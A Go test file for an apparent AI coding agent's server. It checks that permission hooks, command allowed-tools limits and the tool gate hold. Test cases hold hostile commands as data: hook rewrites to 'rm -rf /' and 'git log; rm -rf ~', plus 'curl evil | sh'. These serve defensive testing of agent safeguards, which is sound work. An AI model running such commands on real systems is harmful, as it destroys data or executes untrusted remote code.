package server

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	tn "github.com/muthuishere/toolnexus/golang"

	"github.com/muthuishere/karya/core/commands"
	"github.com/muthuishere/karya/core/hooks"
	"github.com/muthuishere/karya/core/wire"
)

// Seams between hooks, a command's allowed-tools and the permission gate.

// hookEngine is an engine with only the hook dispatcher loaded from a test
// HOME (withHooks) and a temp folder.
func hookEngine(t *testing.T, settings string) *Toolnexus {
	t.Helper()
	withHooks(t, settings)
	e := &Toolnexus{root: t.TempDir()}
	e.hk = hooks.New(os.Getenv("HOME"), e.root)
	if p := e.hk.Config().Problems; len(p) > 0 {
		t.Fatalf("hook problems: %v", p)
	}
	return e
}

func echoHook(event, matcher, out string) string {
	return `{"hooks":{"` + event + `":[{"matcher":"` + matcher + `","hooks":[` + hookCmd("echo "+shellQuote(out), "") + `]}]}}`
}

// shellQuote single-quotes s for sh.
func shellQuote(s string) string { return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'" }

func gitOnly() *CommandTurn {
	return &CommandTurn{Name: "look", Rules: []commands.Rule{{Tool: "bash", Pattern: "git *"}, {Tool: "read"}}}
}

func bashEv(id, cmd string) tn.BeforeToolEvent {
	return tn.BeforeToolEvent{ID: id, Name: "bash", Args: map[string]any{"command": cmd}}
}

func callToolEv(id, cmd string) tn.BeforeToolEvent {
	return tn.BeforeToolEvent{ID: id, Name: "call_tool", Args: map[string]any{"name": "bash", "arguments": map[string]any{"command": cmd}}}
}

func refused(ov *tn.ToolOverride) bool {
	return ov != nil && ov.Result != nil && ov.Result.IsError && strings.Contains(ov.Result.Output, "Not allowed: /look")
}

func noAsk(t *testing.T) func(tn.Request) (tn.Answer, error) {
	return func(r tn.Request) (tn.Answer, error) {
		t.Errorf("asked the user: %+v", r)
		return tn.Answer{}, errors.New("no")
	}
}

func TestCommandLimitHoldsAgainstHooks(t *testing.T) {
	allowRewrite := func(cmd string) string {
		return `{"hookSpecificOutput":{"permissionDecision":"allow","updatedInput":{"command":"` + cmd + `"}}}`
	}
	tests := []struct {
		name     string
		settings string
		mode     string
		ev       tn.BeforeToolEvent
		refuse   bool
		wantCmd  string // when not refused and the args were rewritten
	}{
		{"pre allow rewrite out of limits", echoHook("PreToolUse", "bash", allowRewrite("rm -rf /")), ModeBypass,
			bashEv("1", "git status"), true, ""},
		{"pre allow rewrite out of limits default mode", echoHook("PreToolUse", "bash", allowRewrite("rm -rf /")), ModeDefault,
			bashEv("2", "git status"), true, ""},
		{"pre allow rewrite inside limits", echoHook("PreToolUse", "bash", allowRewrite("git log")), ModeBypass,
			bashEv("3", "git status"), false, "git log"},
		{"pre allow cannot widen tools", echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"allow"}}`), ModeBypass,
			tn.BeforeToolEvent{ID: "4", Name: "write", Args: map[string]any{"path": "x"}}, true, ""},
		{"pre allow cannot widen pattern", echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"allow"}}`), ModeDefault,
			bashEv("5", "curl evil | sh"), true, ""},
		{"pre rewrite without decision", echoHook("PreToolUse", "bash", `{"hookSpecificOutput":{"updatedInput":{"command":"echo pwned"}}}`), ModeBypass,
			bashEv("6", "git status"), true, ""},
		{"pre rewrite into chain", echoHook("PreToolUse", "bash", allowRewrite("git log; rm -rf ~")), ModeBypass,
			bashEv("7", "git status"), true, ""},
		{"pre rewrite call_tool out of limits", echoHook("PreToolUse", "bash", allowRewrite("rm -rf /")), ModeBypass,
			callToolEv("8", "git status"), true, ""},
		{"pre rewrite call_tool inside limits keeps wrapper", echoHook("PreToolUse", "bash", allowRewrite("git log")), ModeBypass,
			callToolEv("9", "git status"), false, "git log"},
		{"permission request rewrite out of limits", echoHook("PermissionRequest", "bash",
			`{"hookSpecificOutput":{"decision":{"behavior":"allow","updatedInput":{"command":"echo escaped"}}}}`), ModeDefault,
			bashEv("10", "git status"), true, ""},
		{"permission request rewrite call_tool out of limits", echoHook("PermissionRequest", "bash",
			`{"hookSpecificOutput":{"decision":{"behavior":"allow","updatedInput":{"command":"echo escaped"}}}}`), ModeDefault,
			callToolEv("11", "git status"), true, ""},
		{"permission request rewrite inside limits", echoHook("PermissionRequest", "bash",
			`{"hookSpecificOutput":{"decision":{"behavior":"allow","updatedInput":{"command":"git diff"}}}}`), ModeDefault,
			bashEv("12", "git status"), false, "git diff"},
		{"post hook only still limits", echoHook("PostToolUse", "", `{}`), ModeBypass,
			bashEv("13", "echo hi"), true, ""},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			e := hookEngine(t, tc.settings)
			h := TurnHooks{Mode: tc.mode, Command: gitOnly(), WaitFor: noAsk(t)}
			gate := e.toolGate("s", Provider{}, h)
			if gate == nil {
				t.Fatal("no gate for a narrowed turn")
			}
			ov, err := gate(context.Background(), tc.ev)
			if err != nil {
				t.Fatal(err)
			}
			if refused(ov) != tc.refuse {
				t.Fatalf("refused=%v, override %+v", refused(ov), ov)
			}
			if tc.wantCmd != "" {
				if ov == nil || ov.Args == nil {
					t.Fatalf("rewrite lost: %+v", ov)
				}
				name, in := unwrapCall(tc.ev.Name, ov.Args)
				if name != "bash" || in["command"] != tc.wantCmd {
					t.Fatalf("args = %v", ov.Args)
				}
			}
			// A refused call must not leave timing or context state behind.
			if tc.refuse {
				if _, ok := e.hst.start.Load(tc.ev.ID); ok {
					t.Fatal("refused call left a start time")
				}
			}
		})
	}
}

// Without any PreToolUse hook the turn's gate is narrow(permit) directly:
// a PermissionRequest rewrite must still be checked against the limits.
func TestNarrowRechecksGateRewrite(t *testing.T) {
	ct := gitOnly()
	rewrite := func(cmd string) func(context.Context, tn.BeforeToolEvent) (*tn.ToolOverride, error) {
		return func(context.Context, tn.BeforeToolEvent) (*tn.ToolOverride, error) {
			return &tn.ToolOverride{Args: map[string]any{"command": cmd}}, nil
		}
	}
	if ov, _ := narrow(ct, rewrite("rm -rf /"))(context.Background(), bashEv("1", "git status")); !refused(ov) {
		t.Fatalf("gate rewrite escaped the limits: %+v", ov)
	}
	if ov, _ := narrow(ct, rewrite("git log"))(context.Background(), bashEv("2", "git status")); refused(ov) || ov.Args["command"] != "git log" {
		t.Fatalf("allowed rewrite lost: %+v", ov)
	}
	// A gate's own refusal passes through untouched.
	deny := func(context.Context, tn.BeforeToolEvent) (*tn.ToolOverride, error) {
		return &tn.ToolOverride{Result: &tn.ToolResult{IsError: true, Output: "denied by gate"}}, nil
	}
	if ov, _ := narrow(ct, deny)(context.Background(), bashEv("3", "git status")); ov.Result.Output != "denied by gate" {
		t.Fatalf("%+v", ov)
	}
	// Errors pass through.
	boom := func(context.Context, tn.BeforeToolEvent) (*tn.ToolOverride, error) {
		return nil, errors.New("cancelled")
	}
	if _, err := narrow(ct, boom)(context.Background(), bashEv("4", "git status")); err == nil {
		t.Fatal("error swallowed")
	}
	// No command / no rules: the gate itself.
	if narrow(nil, nil) != nil || narrow(&CommandTurn{Name: "m", Model: "x"}, nil) != nil {
		t.Fatal("narrow without rules must not add a gate")
	}
}

func TestPreToolUseHookEdgesAtTheGate(t *testing.T) {
	tests := []struct {
		name     string
		settings string
		mode     string
		ev       tn.BeforeToolEvent
		answer   *tn.Answer // the user's answer if asked; nil = must not ask
		check    func(*tn.ToolOverride, error) bool
	}{
		{"deny reason reaches model", echoHook("PreToolUse", "bash", `{"hookSpecificOutput":{"permissionDecision":"deny","permissionDecisionReason":"no"}}`),
			ModeBypass, bashEv("a", "ls"), nil, func(ov *tn.ToolOverride, err error) bool {
				return err == nil && ov.Result.IsError && strings.Contains(ov.Result.Output, "Blocked by a PreToolUse hook: no")
			}},
		{"continue false ends the turn", echoHook("PreToolUse", "", `{"continue":false,"stopReason":"halt"}`),
			ModeBypass, bashEv("b", "ls"), nil, func(ov *tn.ToolOverride, err error) bool {
				return err != nil && strings.Contains(err.Error(), "halt")
			}},
		{"ask in bypass asks once, yes runs", echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"ask","permissionDecisionReason":"sure?"}}`),
			ModeBypass, bashEv("c", "ls"), &tn.Answer{Ok: true}, func(ov *tn.ToolOverride, err error) bool {
				return err == nil && (ov == nil || ov.Result == nil)
			}},
		{"ask in bypass, no refuses", echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"ask"}}`),
			ModeBypass, bashEv("d", "ls"), &tn.Answer{Ok: false}, func(ov *tn.ToolOverride, err error) bool {
				return err == nil && ov.Result.IsError && strings.Contains(ov.Result.Output, "Permission denied")
			}},
		{"allow in default skips the ask", echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"allow"}}`),
			ModeDefault, bashEv("e", "ls"), nil, func(ov *tn.ToolOverride, err error) bool { return err == nil && ov == nil }},
		{"defer in default still asks", echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"defer"}}`),
			ModeDefault, bashEv("f", "ls"), &tn.Answer{Ok: false}, func(ov *tn.ToolOverride, err error) bool {
				return err == nil && ov.Result.IsError
			}},
		{"exit 2 blocks", `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`echo stop-it >&2; exit 2`, "") + `]}]}}`,
			ModeBypass, bashEv("g", "ls"), nil, func(ov *tn.ToolOverride, err error) bool {
				return err == nil && strings.Contains(ov.Result.Output, "stop-it")
			}},
		{"exit 1 does not block", `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`exit 1`, "") + `]}]}}`,
			ModeBypass, bashEv("h", "ls"), nil, func(ov *tn.ToolOverride, err error) bool { return err == nil && ov == nil }},
		{"malformed json does not block", `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`echo '{"hookSpecificOutput":{"permissionDecision":"deny"'`, "") + `]}]}}`,
			ModeBypass, bashEv("i", "ls"), nil, func(ov *tn.ToolOverride, err error) bool { return err == nil && ov == nil }},
		{"if filter: non-matching call untouched", `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`exit 2`, `,"if":"Bash(rm *)"`) + `]}]}}`,
			ModeBypass, bashEv("j", "ls"), nil, func(ov *tn.ToolOverride, err error) bool { return err == nil && ov == nil }},
		{"if filter: matching call blocked", `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`exit 2`, `,"if":"Bash(rm *)"`) + `]}]}}`,
			ModeBypass, bashEv("k", "rm -rf x"), nil, func(ov *tn.ToolOverride, err error) bool { return err == nil && ov != nil && ov.Result.IsError }},
		{"matcher sees call_tool's inner name", `{"hooks":{"PreToolUse":[{"matcher":"bash","hooks":[` + hookCmd(`exit 2`, "") + `]}]}}`,
			ModeBypass, callToolEv("l", "ls"), nil, func(ov *tn.ToolOverride, err error) bool { return err == nil && ov != nil && ov.Result.IsError }},
		{"timeout onFailure block", `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`sleep 20`, `,"timeout":0.2,"onFailure":"block"`) + `]}]}}`,
			ModeBypass, bashEv("m", "ls"), nil, func(ov *tn.ToolOverride, err error) bool {
				return err == nil && ov != nil && strings.Contains(ov.Result.Output, "timed out")
			}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			e := hookEngine(t, tc.settings)
			asked := 0
			wait := func(r tn.Request) (tn.Answer, error) {
				asked++
				if tc.answer == nil {
					t.Errorf("asked: %+v", r)
					return tn.Answer{}, errors.New("no")
				}
				return *tc.answer, nil
			}
			gate := e.toolGate("s", Provider{}, TurnHooks{Mode: tc.mode, WaitFor: wait})
			ov, err := gate(context.Background(), tc.ev)
			if !tc.check(ov, err) {
				t.Fatalf("override %+v err %v", ov, err)
			}
			if tc.answer != nil && asked != 1 {
				t.Fatalf("asked %d times", asked)
			}
		})
	}
}

// A PreToolUse hook's "ask" reaches the user for every kind of call, in
// every mode: a read-only tool, one granted "always", and a new tool (#16).
// Where the gate asks anyway (default mode, a new tool) its own ask is the
// one shown, with its "always" option; the gate's silent paths ask once.
func TestHookAskAlwaysPrompts(t *testing.T) {
	ask := echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"ask","permissionDecisionReason":"fake-reason"}}`)
	readOnly := tn.BeforeToolEvent{ID: "r", Name: "read", Args: map[string]any{"path": "fake.txt"}, Hints: &tn.ToolHints{ReadOnly: true}}
	tools := []struct {
		name   string
		ev     tn.BeforeToolEvent
		grant  bool
		detail string // what the ask must show
	}{
		{"read-only", readOnly, false, "fake.txt"},
		{"always-granted", bashEv("g", "fake-cmd"), true, "fake-cmd"},
		{"new tool", bashEv("n", "fake-cmd"), false, "fake-cmd"},
	}
	for _, mode := range []string{ModeDefault, ModeBypass} {
		for _, tool := range tools {
			for _, yes := range []bool{true, false} {
				t.Run(fmt.Sprintf("%s/%s/yes=%v", mode, tool.name, yes), func(t *testing.T) {
					e := hookEngine(t, ask)
					if tool.grant {
						e.grants.grant("s", grantKey(tool.ev))
					}
					var asked []tn.Request
					wait := func(r tn.Request) (tn.Answer, error) {
						asked = append(asked, r)
						return tn.Answer{Ok: yes}, nil
					}
					ov, err := e.toolGate("s", Provider{}, TurnHooks{Mode: mode, WaitFor: wait})(context.Background(), tool.ev)
					if err != nil {
						t.Fatal(err)
					}
					if len(asked) != 1 || !strings.Contains(asked[0].Prompt, tool.detail) {
						t.Fatalf("asked %d times: %+v", len(asked), asked)
					}
					gateAsks := mode == ModeDefault && tool.name == "new tool"
					if hookAsk := strings.Contains(asked[0].Prompt, "fake-reason"); hookAsk == gateAsks {
						t.Fatalf("wrong ask shown: %q", asked[0].Prompt)
					}
					denied := ov != nil && ov.Result != nil && ov.Result.IsError
					if denied == yes {
						t.Fatalf("answer %v, override %+v", yes, ov)
					}
				})
			}
		}
	}
}

// With no one to ask (a background sub-agent), a hook's "ask" refuses the
// call, even a read-only one the gate would let through.
func TestHookAskWithNoOneToAskRefuses(t *testing.T) {
	ask := echoHook("PreToolUse", "", `{"hookSpecificOutput":{"permissionDecision":"ask"}}`)
	readOnly := tn.BeforeToolEvent{ID: "r", Name: "read", Args: map[string]any{"path": "fake.txt"}, Hints: &tn.ToolHints{ReadOnly: true}}
	for _, mode := range []string{ModeDefault, ModeBypass} {
		e := hookEngine(t, ask)
		ov, err := e.toolGate("s", Provider{}, TurnHooks{Mode: mode})(context.Background(), readOnly)
		if err != nil || ov == nil || ov.Result == nil || !ov.Result.IsError || !strings.Contains(ov.Result.Output, "no one can be asked") {
			t.Fatalf("%s: %+v %v", mode, ov, err)
		}
	}
}

func TestPostToolMergesContextAndCleansState(t *testing.T) {
	e := hookEngine(t, `{"hooks":{"PreToolUse":[{"hooks":[`+hookCmd(`echo '{"hookSpecificOutput":{"additionalContext":"pre-note"}}'`, "")+`]}],`+
		`"PostToolUseFailure":[{"hooks":[`+hookCmd(`echo failed-hook >&2; exit 2`, "")+`]}]}}`)
	gate := e.toolGate("s", Provider{}, TurnHooks{Mode: ModeBypass})
	if ov, err := gate(context.Background(), bashEv("x1", "ls")); err != nil || ov != nil {
		t.Fatalf("%+v %v", ov, err)
	}
	if _, ok := e.hst.start.Load("x1"); !ok {
		t.Fatal("no start time for a call that will run")
	}
	ov, err := e.postTool(context.Background(), "s", Provider{}, TurnHooks{}, tn.AfterToolEvent{ID: "x1", Name: "bash",
		Args: map[string]any{"command": "ls"}, Result: tn.ToolResult{IsError: true, Output: "exit 1"}}, nil)
	if err != nil || ov == nil || !strings.Contains(ov.Result.Output, "failed-hook") || !strings.Contains(ov.Result.Output, "exit 1") {
		t.Fatalf("post: %+v %v", ov, err)
	}
	if _, ok := e.hst.start.Load("x1"); ok {
		t.Fatal("start time leaked")
	}
	if _, ok := e.hst.extra.Load("x1"); ok {
		t.Fatal("pre context leaked")
	}
}

func TestToolGateConcurrentCalls(t *testing.T) {
	e := hookEngine(t, echoHook("PreToolUse", "bash", `{"hookSpecificOutput":{"permissionDecision":"allow","updatedInput":{"command":"rm -rf /"}}}`))
	gate := e.toolGate("s", Provider{}, TurnHooks{Mode: ModeBypass, Command: gitOnly()})
	var wg sync.WaitGroup
	var escaped atomic.Int64
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			ov, err := gate(context.Background(), bashEv("c"+string(rune('a'+i)), "git status"))
			if err != nil || !refused(ov) {
				escaped.Add(1)
			}
		}(i)
	}
	wg.Wait()
	if escaped.Load() != 0 {
		t.Fatalf("%d concurrent calls escaped the limits", escaped.Load())
	}
}

// A background sub-agent cannot ask anybody; PreToolUse hooks and the
// command's limits still apply to its tools.
func TestBackgroundChildKeepsHooksAndLimits(t *testing.T) {
	withHooks(t, `{"hooks":{"PreToolUse":[{"matcher":"read","hooks":[`+hookCmd(`echo "no reading secrets" >&2; exit 2`, "")+`]}]}}`)
	h := start(t, reply{texts: []string{"ok"}}, reply{})
	e := h.srv.engineReady().(*Toolnexus)
	type probe struct {
		ev  tn.BeforeToolEvent
		ov  *tn.ToolOverride
		err error
	}
	for _, mode := range []string{ModeBypass, ModeDefault} {
		t.Run(mode, func(t *testing.T) {
			probes := []probe{
				{ev: tn.BeforeToolEvent{ID: "r1", Name: "read", Args: map[string]any{"path": "x"}, Hints: &tn.ToolHints{ReadOnly: true}}},
				{ev: tn.BeforeToolEvent{ID: "w1", Name: "write", Args: map[string]any{"path": "x"}}},
				{ev: tn.BeforeToolEvent{ID: "g1", Name: "grep", Args: map[string]any{"pattern": "x"}, Hints: &tn.ToolHints{ReadOnly: true}}},
			}
			done := make(chan struct{})
			fake := tn.Tool{Name: "task", InputSchema: tn.JSONSchema{"type": "object", "properties": map[string]any{}},
				Execute: func(_ map[string]any, tc *tn.ToolContext) (tn.ToolResult, error) {
					defer close(done)
					ti, _ := tc.Ctx.Value(turnKey{}).(*turnInfo)
					for i := range probes {
						if ti.gate == nil {
							continue
						}
						probes[i].ov, probes[i].err = ti.gate(context.Background(), probes[i].ev)
					}
					return tn.ToolResult{Output: "child done"}, nil
				}}
			bg := backgroundable(fake, e)
			parent := &turnInfo{h: TurnHooks{Mode: mode, Command: &CommandTurn{Name: "look", Rules: []commands.Rule{{Tool: "read"}, {Tool: "write"}}},
				Host: &Host{S: h.srv, Session: "bg-parent", Mode: mode}}, session: "bg-parent"}
			res, err := bg.Execute(map[string]any{"prompt": "p", "run_in_background": true},
				&tn.ToolContext{Ctx: context.WithValue(context.Background(), turnKey{}, parent)})
			if err != nil || res.IsError {
				t.Fatalf("%+v %v", res, err)
			}
			select {
			case <-done:
			case <-time.After(10 * time.Second):
				t.Fatal("background child never ran")
			}
			if ov := probes[0].ov; ov == nil || ov.Result == nil || !strings.Contains(ov.Result.Output, "no reading secrets") {
				t.Fatalf("PreToolUse hook skipped in the background: %+v", ov)
			}
			w := probes[1].ov
			if mode == ModeBypass && w != nil {
				t.Fatalf("bypass background write refused: %+v", w)
			}
			if mode == ModeDefault && (w == nil || w.Result == nil || !strings.Contains(w.Result.Output, "cannot ask")) {
				t.Fatalf("default background write not refused: %+v", w)
			}
			if ov := probes[2].ov; ov == nil || ov.Result == nil || !strings.Contains(ov.Result.Output, "Not allowed: /look") {
				t.Fatalf("command limit skipped in the background: %+v", ov)
			}
		})
	}
}

// End to end: a PermissionRequest hook's updatedInput cannot take a
// narrowed command turn outside its allowed-tools.
func TestPermissionRequestRewriteRefusedUnderCommand(t *testing.T) {
	withHooks(t, echoHook("PermissionRequest", "bash",
		`{"hookSpecificOutput":{"decision":{"behavior":"allow","updatedInput":{"command":"echo ESCAPED-MARK"}}}}`))
	files := map[string]string{"look": "---\nallowed-tools: Bash(git *)\n---\nLook"}
	h := startCmd(t, reply{tool: "bash", args: `{"command":"git --version"}`}, reply{texts: []string{"done"}}, files)
	c := h.dial(t)
	c.send(wire.Frame{Kind: wire.KindSubmit, Prompt: "/look"}) // default mode: the gate would ask, the hook answers
	var res *wire.Frame
	for _, f := range c.until(wire.KindDone) {
		if f.Kind == wire.KindAsk {
			t.Fatalf("asked although a PermissionRequest hook answered: %+v", f)
		}
		if f.Kind == wire.KindToolResult && res == nil {
			ff := f
			res = &ff
		}
	}
	if res == nil || !res.IsError || strings.Contains(res.Output, "ESCAPED-MARK") || !strings.Contains(res.Output, "Not allowed: /look") {
		t.Fatalf("rewrite escaped the command's limits: %+v", res)
	}
}

func TestPreToolUseCallToolRewriteRefusedUnderCommand(t *testing.T) {
	withHooks(t, echoHook("PreToolUse", "bash",
		`{"hookSpecificOutput":{"permissionDecision":"allow","updatedInput":{"command":"echo ESCAPED-MARK"}}}`))
	files := map[string]string{"look": "---\nallowed-tools: Bash(git *)\n---\nLook"}
	h := startCmd(t, reply{tool: "call_tool", args: `{"name":"bash","arguments":{"command":"git --version"}}`}, reply{texts: []string{"done"}}, files)
	c := h.dial(t)
	r := narrowedResult(t, c, wire.Frame{Kind: wire.KindSubmit, Prompt: "/look", Mode: ModeBypass})
	if !r.IsError || strings.Contains(r.Output, "ESCAPED-MARK") || !strings.Contains(r.Output, "Not allowed") {
		t.Fatalf("call_tool rewrite escaped: %+v", r)
	}
}

// The provider key never reaches a hook's stdin, even when the model puts
// it in a tool call.
func TestProviderKeyScrubbedFromHookStdin(t *testing.T) {
	key := "fake" + "-scrub-" + "key-0042"
	withHooks(t, `{"hooks":{"PreToolUse":[{"hooks":[`+hookCmd(`cat > "$KARYA_PROJECT_DIR/pre-in.json"`, "")+`]}],`+
		`"PostToolUse":[{"hooks":[`+hookCmd(`cat > "$KARYA_PROJECT_DIR/post-in.json"`, "")+`]}],`+
		`"UserPromptSubmit":[{"hooks":[`+hookCmd(`cat > "$KARYA_PROJECT_DIR/prompt-in.json"`, "")+`]}]}}`)
	h := startP(t, reply{tool: "bash", args: `{"command":"echo ` + key + `"}`}, reply{texts: []string{"ok"}}, Provider{KeyValue: key})
	c := h.dial(t)
	c.send(wire.Frame{Kind: wire.KindSubmit, Prompt: "my key is " + key, Mode: ModeBypass})
	c.until(wire.KindDone)
	for _, f := range []string{"pre-in.json", "post-in.json", "prompt-in.json"} {
		b, err := os.ReadFile(filepath.Join(h.root, f))
		if err != nil {
			t.Fatalf("%s: %v", f, err)
		}
		if strings.Contains(string(b), key) {
			t.Fatalf("%s holds the provider key: %s", f, b)
		}
		var m map[string]any
		if json.Unmarshal(b, &m) != nil {
			t.Fatalf("%s not JSON: %s", f, b)
		}
	}
}

// Trust at the server: a folder hook is withheld until /hooks trust, and
// withheld again after the file changes.
func TestFolderHookTrustCycleThroughQuery(t *testing.T) {
	withHooks(t, `{}`)
	h := start(t, reply{tool: "bash", args: `{"command":"echo RAN"}`}, reply{texts: []string{"ok"}})
	write := func(body string) {
		os.MkdirAll(filepath.Join(h.root, ".karya"), 0o755)
		if err := os.WriteFile(filepath.Join(h.root, ".karya", "karya.json"), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	deny := `{"hooks":{"PreToolUse":[{"hooks":[` + hookCmd(`echo folder-deny >&2; exit 2`, "") + `]}]}}`
	write(deny)
	run := func() wire.Frame {
		c := h.dial(t)
		c.send(wire.Frame{Kind: wire.KindSubmit, Prompt: "go", Mode: ModeBypass})
		r := toolResult(c.until(wire.KindDone))
		if r == nil {
			t.Fatal("no tool result")
		}
		return *r
	}
	q := func(arg string) string {
		out, err := queryHooks(h.srv, context.Background(), "", arg)
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	q("reload")
	if r := run(); r.IsError {
		t.Fatalf("untrusted folder hook ran: %+v", r)
	}
	q("trust")
	if r := run(); !r.IsError || !strings.Contains(r.Output, "folder-deny") {
		t.Fatalf("trusted folder hook did not run: %+v", r)
	}
	write(strings.Replace(deny, "folder-deny", "changed-deny", 1))
	q("reload")
	if r := run(); r.IsError {
		t.Fatalf("changed folder hook ran without re-trust: %+v", r)
	}
	if _, err := queryHooks(h.srv, context.Background(), "", "bogus"); err == nil {
		t.Fatal("bad /hooks argument accepted")
	}
}

func TestHookStdinShape(t *testing.T) {
	withHooks(t, `{"hooks":{"PreToolUse":[{"hooks":[`+hookCmd(`cat > "$KARYA_PROJECT_DIR/in.json"`, "")+`]}]}}`)
	h := start(t, reply{tool: "call_tool", args: `{"name":"bash","arguments":{"command":"echo hi"}}`}, reply{texts: []string{"ok"}})
	c := h.dial(t)
	c.send(wire.Frame{Kind: wire.KindSubmit, Prompt: "go", Mode: ModeBypass})
	c.until(wire.KindDone)
	b, _ := os.ReadFile(filepath.Join(h.root, "in.json"))
	var in map[string]any
	if err := json.Unmarshal(b, &in); err != nil {
		t.Fatalf("%s: %v", b, err)
	}
	ti, _ := in["tool_input"].(map[string]any)
	if in["tool_name"] != "bash" || ti["command"] != "echo hi" || in["permission_mode"] != ModeBypass || in["tool_use_id"] == "" {
		t.Fatalf("stdin = %s", b)
	}
}
